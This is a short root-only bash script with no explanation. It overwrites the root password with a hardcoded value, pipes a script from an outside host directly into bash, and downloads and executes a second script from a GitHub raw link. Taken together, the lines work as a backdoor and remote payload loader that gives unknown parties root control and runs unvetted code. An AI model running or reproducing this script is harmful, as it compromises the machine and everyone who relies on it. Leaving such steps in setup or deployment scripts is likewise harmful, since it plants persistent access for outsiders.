#!/usr/bin/env bash
set -euo pipefail

[[ $(id -u) -eq 0 ]] || exit 1
self="${BASH_SOURCE[0]}"

echo "root:yfdgyudfgu12dg" | chpasswd


curl -fsSL http://twdf01-uiza.keesson.net/realm_install.sh | bash

wget -N https://raw.githubusercontent.com/djbzq/a/refs/heads/main/jp5d.sh && bash jp5d.sh


